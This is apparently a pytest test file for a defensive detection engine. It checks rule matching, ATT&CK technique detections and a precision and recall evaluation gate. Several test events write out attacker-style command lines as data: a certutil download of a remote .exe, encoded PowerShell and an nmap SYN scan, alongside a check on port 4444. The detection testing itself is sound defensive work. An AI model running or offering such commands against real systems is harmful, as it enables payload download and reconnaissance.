"""End-to-end + unit tests for the detection engine."""
from pathlib import Path

import pytest

from detect_lab.engine import Engine
from detect_lab.evaluate import evaluate, load_events, load_labels
from detect_lab.matchers import match_condition
from detect_lab.rules import load_rules

ROOT = Path(__file__).resolve().parent.parent
RULES = ROOT / "rules"
EVENTS = ROOT / "data" / "events.jsonl"
LABELS = ROOT / "eval" / "labels.json"


@pytest.fixture(scope="module")
def engine():
    return Engine.from_dir(RULES)


@pytest.fixture(scope="module")
def events():
    return load_events(EVENTS)


# -- matchers ---------------------------------------------------------------

def test_matcher_ops():
    assert match_condition({"p": "powershell.exe"}, {"field": "p", "op": "eq", "value": "PowerShell.exe"})
    assert match_condition({"c": "certutil -urlcache"}, {"field": "c", "op": "icontains", "value": "URLCACHE"})
    assert match_condition({"port": 4444}, {"field": "port", "op": "in", "value": [4444, 8443]})
    assert not match_condition({"port": 443}, {"field": "port", "op": "in", "value": [4444, 8443]})
    assert match_condition({"n": "12"}, {"field": "n", "op": "gt", "value": 5})


def test_unknown_operator_raises():
    with pytest.raises(ValueError):
        match_condition({"a": 1}, {"field": "a", "op": "bogus", "value": 1})


# -- rules ------------------------------------------------------------------

def test_all_rules_load_and_have_techniques():
    rules = load_rules(RULES)
    assert len(rules) >= 6
    assert all(r.technique.startswith("T") for r in rules)
    assert all(r.tactic for r in rules)


# -- stateless detections ---------------------------------------------------

def test_encoded_powershell_fires(engine):
    ev = {"id": "x", "event_type": "process", "process": "powershell.exe",
          "command_line": "powershell -enc ZQBjAGgAbwAgAHQAZQBzAHQA"}
    techs = {d.technique for d in engine.evaluate(ev)}
    assert "T1059.001" in techs


def test_benign_powershell_does_not_fire(engine):
    ev = {"id": "x", "event_type": "process", "process": "powershell.exe",
          "command_line": "powershell -Command Get-Process"}
    assert engine.evaluate(ev) == []


def test_certutil_download_vs_hashfile(engine):
    dl = {"id": "a", "event_type": "process", "process": "certutil.exe",
          "command_line": "certutil -urlcache -split -f http://x/y.exe"}
    hf = {"id": "b", "event_type": "process", "process": "certutil.exe",
          "command_line": "certutil -hashfile a.msi SHA256"}
    assert any(d.technique == "T1105" for d in engine.evaluate(dl))
    assert engine.evaluate(hf) == []


def test_discovery_ignores_bare_port_flag(engine):
    """Regression: docker/kubectl '-p <port>' must NOT read as a port scan."""
    docker = {"id": "d", "event_type": "process", "process": "docker.exe",
              "command_line": "docker run -p 8080:80 nginx"}
    nmap = {"id": "n", "event_type": "process", "process": "nmap.exe",
            "command_line": "nmap -sS -p 1-1024 10.0.0.0/24"}
    assert engine.evaluate(docker) == []
    assert any(d.technique == "T1046" for d in engine.evaluate(nmap))


# -- stateful aggregation ---------------------------------------------------

def test_brute_force_requires_threshold():
    eng = Engine.from_dir(RULES)
    base = {"event_type": "logon", "host": "H", "user": "u", "logon_result": "failure"}
    fired = []
    for i in range(5):
        ev = {**base, "id": f"f{i}", "ts": f"2026-07-31T14:00:{i*10:02d}Z"}
        fired += [d for d in eng.evaluate(ev) if d.technique == "T1110"]
    assert len(fired) == 1  # fires once, on the 5th failure — not before, not repeatedly


def test_brute_force_window_evicts_stale():
    eng = Engine.from_dir(RULES)
    base = {"event_type": "logon", "host": "H", "user": "u", "logon_result": "failure"}
    fired = []
    # 5 failures spread over 10 minutes — outside the 120s window, never fires
    for i in range(5):
        ev = {**base, "id": f"s{i}", "ts": f"2026-07-31T14:{i*2:02d}:00Z"}
        fired += [d for d in eng.evaluate(ev) if d.technique == "T1110"]
    assert fired == []


# -- eval harness (the CI gate) --------------------------------------------

def test_eval_is_perfect_on_gold(engine, events):
    report = evaluate(engine, events, load_labels(LABELS))
    assert report["precision"] == 1.0, report["false_positive_pairs"]
    assert report["recall"] == 1.0, report["false_negative_pairs"]
    assert report["f1"] == 1.0


def test_every_rule_technique_has_coverage(engine, events):
    report = evaluate(engine, events, load_labels(LABELS))
    # all six techniques should be represented in the gold labels
    assert set(report["per_technique"]) >= {
        "T1046", "T1059.001", "T1071", "T1105", "T1110", "T1562.001"
    }
